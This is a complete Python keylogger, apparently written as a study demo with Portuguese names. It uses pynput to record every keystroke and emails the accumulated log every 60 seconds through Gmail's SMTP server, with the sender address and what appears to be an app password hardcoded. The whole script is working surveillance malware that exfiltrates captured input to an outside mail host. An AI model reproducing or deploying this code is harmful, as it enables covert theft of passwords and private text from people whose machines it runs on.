from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer, Lock

_log_parts = []
_lock = Lock()

EMAIL_ORIGEM = "demo.keylogger.estudos@gmail.com"
EMAIL_DESTINO = "demo.keylogger.estudos@gmail.com"
SENHA_EMAIL = "odjq kalj vvcm pcks" 

def _append_to_log(s: str):
    with _lock:
        _log_parts.append(s)

def enviar_email(interval_seconds=60):
    try:
        with _lock:
            body = "".join(_log_parts)
            _log_parts.clear()

        if body:
            msg = MIMEText(body)
            msg['Subject'] = "Dados capturados pelo keylogger"
            msg['From'] = EMAIL_ORIGEM
            msg['To'] = EMAIL_DESTINO

            try:
                server = smtplib.SMTP("smtp.gmail.com", 587, timeout=20)
                server.ehlo()
                server.starttls()
                server.login(EMAIL_ORIGEM, SENHA_EMAIL)
                server.send_message(msg)
                server.quit()
                print("[*] Email enviado com sucesso")
            except Exception as e:
                print("[!] Erro ao enviar email:", e)
                with _lock:
                    _log_parts.insert(0, body)
    finally:
        t = Timer(interval_seconds, enviar_email, args=(interval_seconds,))
        t.daemon = True
        t.start()

def on_press(key):
    try:
        ch = getattr(key, "char", None)
        if ch is not None:
            _append_to_log(ch)
            return
    except Exception:
        pass
    try:
        if key == keyboard.Key.space:
            _append_to_log(" ")
        elif key == keyboard.Key.enter:
            _append_to_log("\n")
        elif key == keyboard.Key.tab:
            _append_to_log("\t")
        elif key == keyboard.Key.backspace:
            _append_to_log("[BACKSPACE]")
        elif key == keyboard.Key.esc:
            _append_to_log("[ESC]")
        else:
            _append_to_log(f"[{key}]")
    except Exception as e:
        print("[!] Erro no on_press:", e)

if __name__ == "__main__":
    try:
        enviar_email(60)
        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("\n[*] Interrompido pelo usuário. Saindo...")
    except Exception as e:
        print("[!] Erro fatal:", e)
